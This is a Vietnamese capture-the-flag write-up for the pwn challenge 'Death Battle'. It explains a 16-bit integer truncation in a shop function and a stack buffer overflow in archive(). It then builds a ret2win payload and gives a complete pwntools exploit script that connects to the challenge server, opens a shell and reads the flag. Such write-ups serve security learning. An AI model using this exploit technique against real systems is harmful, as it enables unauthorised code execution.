# Death Battle

**Category:** Pwn  
**Binary:** arena  

## 1. Checksec và phân tích ban đầu

Dùng checksec để kiểm tra các cơ chế bảo vệ của binary.

```bash
checksec --file=./arena
```

<img width="413" height="116" alt="image" src="https://github.com/user-attachments/assets/079e7290-9ae1-43b6-9e87-0d08a72b4aec" />


Binary không bật Canary và PIE. Khi kiểm tra các hàm bằng Ghidra, thấy hàm `win()` có gọi `system("/bin/sh")` nhưng không được sử dụng trong luồng thực thi thông thường.

Vì vậy, nghĩ đến hướng khai thác ret2win để ghi đè địa chỉ trả về để chuyển chương trình đến hàm `win()`.

<img width="489" height="149" alt="image" src="https://github.com/user-attachments/assets/6aaf66e2-dd09-4cf7-8769-2d53051d6faf" />

## 2. Phân tích luồng chương trình

Bắt đầu đọc hàm `main()` và thấy bốn hàm:

- `choose_hero()`
- `tournament()`
- `seal_shop()`
- `archive()`

Tiếp tục phân tích các hàm này để tìm cách tiếp cận hàm `win()`.

<img width="618" height="326" alt="image" src="https://github.com/user-attachments/assets/2853ff06-84dd-43d4-ab8d-52b957fb9398" />


Đến `seal_shop()`, nhận thấy phần tính toán giá và thanh toán hơi phức tạp nên quyết định kiểm tra kỹ hơn.

## 3. Khai thác lỗi trong seal_shop()

Thấy hàm `market_rate()`:

```c
return (uint)*(ushort *)(param_1 + 6) * 900 + 0x4b0;
```

Hàm này tính giá mỗi seal dựa trên số trận thắng. Sau khi thắng hai trận, giá mỗi seal là:

```text
2 * 900 + 1200 = 3000
```

Nhìn tiếp `record_order()`, thấy tổng chi phí được lưu vào một trường 16-bit:

```c
param_1[2] = sVar1 * param_3;
```

Trong khi đó, `settle_order()` đọc giá trị này dưới dạng `unsigned short`.

Điều này có thể gây ra integer truncation khi tổng chi phí vượt quá giới hạn của kiểu dữ liệu 16-bit (65535).

Sau khi hoàn thành tournament, người chơi có 5000 gold. Vì vậy, mua 22 seals chỉ bị tính 464 gold, đủ để vượt qua điều kiện thanh toán =)))) (lưu ý là nếu chọn 1 số quá lớn thì nó sẽ overflow 1 số cũng quá lớn và không được).

Chọn 22 seals là pass.

<img width="514" height="124" alt="image" src="https://github.com/user-attachments/assets/63e5e9de-5639-446c-95e7-f1738a1322a8" />
<img width="591" height="179" alt="image" src="https://github.com/user-attachments/assets/a8294cc8-cd33-41dc-9bbc-799360e4c6d2" />

<img width="639" height="196" alt="image" src="https://github.com/user-attachments/assets/177f36c4-b5e0-49e2-a6f4-471c01e14187" />

## 4. Phân tích archive()

Sau khi mua đủ seals, chương trình chuyển sang hàm `archive()`.

Trong hàm này, thấy đoạn code:

```c
undefined1 local_58[76];

fread(local_58, 1, 0x68, stdin);
```

Buffer chỉ có kích thước 76 bytes, nhưng `fread()` có thể đọc tối đa 104 bytes.

Do đó, dữ liệu đầu vào có thể vượt quá kích thước buffer và ghi đè các dữ liệu khác trên stack, dẫn đến **stack buffer overflow.**

**Đây chính là vị trí có thể khai thác để thực hiện ret2win.**

<img width="473" height="324" alt="image" src="https://github.com/user-attachments/assets/3b6918d2-d443-4ff7-bdca-264715737578" />

## 5. Xây dựng payload

Sau khi xác định được offset cần thiết để ghi đè địa chỉ trả về là **88 bytes.**

Địa chỉ hàm `win()`:

```text
0x4011b6
```

Địa chỉ gadget `ret`:

```text
0x401016
```

Ban đầu, tôi thử chuyển thẳng đến `win()` nhưng gặp vấn đề về stack alignment. Nên là thêm một gadget `ret` trước địa chỉ hàm `win()`.

Payload:

```python
payload = b'A' * 88
payload += p64(0x401016)
payload += p64(0x4011b6)
```

<img width="1005" height="134" alt="image" src="https://github.com/user-attachments/assets/41c5ebfc-bbed-488d-a32c-f23b6a51cfbc" />

## 6. Exploit

Sau khi hoàn thành payload, dùng pwntools để tự động hóa quá trình:

```python
from pwn import *

HOST = "45.122.249.68"
PORT = 10381

WIN_ADDR = 0x4011b6
RET_ADDR = 0x401016
OFFSET = 88

context.arch = 'amd64'

p = remote(HOST, PORT)

payload = b'A' * OFFSET
payload += p64(RET_ADDR)
payload += p64(WIN_ADDR)

# Choose hero
p.sendlineafter(b'> ', b'1')

# First battle
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'1')

# Second battle
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'1')

# Buy 22 seals
p.sendlineafter(b'> ', b'22')

# Trigger buffer overflow
p.recvuntil(b"Write your champion's inscription:\n")
p.send(payload)

p.interactive()
```

Sau khi chạy exploit, chương trình gọi được hàm `win()` và mở shell thành công.

<img width="657" height="589" alt="image" src="https://github.com/user-attachments/assets/47a5ed9d-bfd7-4526-9e33-68a03ccf8c08" />

## 7. Lấy flag

Sau khi có shell, chỉ cần kiểm tra thư mục gốc là thấy file `flag.txt`.

```bash
cd /
cat flag.txt
```

Flag:

```text
W1{th3_l4st_ch4mp10n_st4nds}
```

<img width="930" height="609" alt="image" src="https://github.com/user-attachments/assets/cd8c8556-d272-4aec-8fc3-6598e8f6c1f3" />
